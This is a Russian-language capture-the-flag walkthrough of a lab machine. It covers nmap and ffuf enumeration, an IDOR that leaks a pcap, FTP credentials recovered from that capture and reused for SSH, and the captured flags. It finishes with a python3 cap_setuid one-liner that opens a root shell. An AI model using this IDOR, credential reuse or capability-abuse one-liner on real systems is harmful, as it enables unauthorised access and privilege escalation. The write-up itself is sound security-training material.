# Первичный скан `nmap`

```bash
# check is host up
nmap --min-rate 10000 -n -Pn -A -sC -sV -v 10.10.10.245 -T5

# Initial port scan
nmap -p- --min-rate 10000 10.10.10.245 -oN nmap.initial -T5
```

```bash
# Detailed service enumeration
nmap -sC -sV -p 21,22,80 -oN nmap.initial 10.10.10.245 -T5
```

Вывод:
```
Starting Nmap 7.95 ( https://nmap.org ) at 2025-11-20 09:06 EST
Nmap scan report for 10.10.10.245
Host is up (0.10s latency).

PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 fa:80:a9:b2:ca:3b:88:69:a4:28:9e:39:0d:27:d5:75 (RSA)
|   256 96:d8:f8:e3:e8:f7:71:36:c5:49:d5:9d:b6:a4:c9:0c (ECDSA)
|_  256 3f:d0:ff:91:eb:3b:f6:e1:9f:2e:8d:de:b3:de:b2:18 (ED25519)
80/tcp open  http    Gunicorn
|_http-title: Security Dashboard
|_http-server-header: gunicorn
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 10.93 seconds
```

---
# Сканирование директорий `ffuf`

```
ffuf -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt:FUZZ -u http://10.10.10.245:80/FUZZ -ic
```

Вывод:
```
data      [Status: 302, Size: 208, Words: 21, Lines: 4, Duration: 130ms]
ip        [Status: 200, Size: 17375, Words: 7260, Lines: 354, Duration: 85ms]
netstat   [Status: 200, Size: 36422, Words: 17619, Lines: 516, Duration: 203ms]
capture   [Status: 302, Size: 220, Words: 21, Lines: 4, Duration: 5223ms]
```

В директории `data` используем `IDOR` и получаем трафик пользователя `0`:

![[Pasted image 20251120172947.png]]

По кнопе `Download` скачиваем `.pcap` файл.

---
# Анализ трафика `pcap`

В пакетах протокола **FTP** видим **логин** и **пароль**:

![[Pasted image 20251120173137.png]]

```
nathan:Buck3tH4TF0RM3!
```

Эти креды подходят к серверу `SSH`:

![[Pasted image 20251120173219.png]]

Пользовательский флаг:

![[Pasted image 20251120173312.png]]

```
52e641da11b2c0894f4f1d3d4fe9c5c4
```

---

# Повышение привилегий

---

## Поиск уязвимостей

Скачал **LinPEAS**:
```
wget https://github.com/peass-ng/PEASS-ng/releases/download/20251115-0322d43c/linpeas.sh
```

Передал на сервер:
```
scp linpeas.sh nathan@10.10.10.245:/tmp/systemd-private-124789471974898314684a8c4837af019985b-upower.service-dni9Nh/
```

Запустил на сервере:
```
sh linpeas.sh
```

Есть возможность выполнять `python3`, имеющий привилегии: `cap_setuid,cap_net_bind_service+eip`.

![[Pasted image 20251120181719.png]]

---

## Эксплуатация уязвимости `python3`

В статье [Linux Capabilities: Setting and Modifying Permissions | Baeldung on Linux](https://www.baeldung.com/linux/set-modify-capability-permissions) можно узнать, что `cap_setuid` позволяют менять UID и GID соответственно.

![[Pasted image 20251120181908.png]]

Значит следующий `python3` скрипт повысит привилегии:

```python
python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'
```

![[Pasted image 20251120182240.png]]

Флаг:
```
154fc5d4e7454a4662979529d01b90c3
```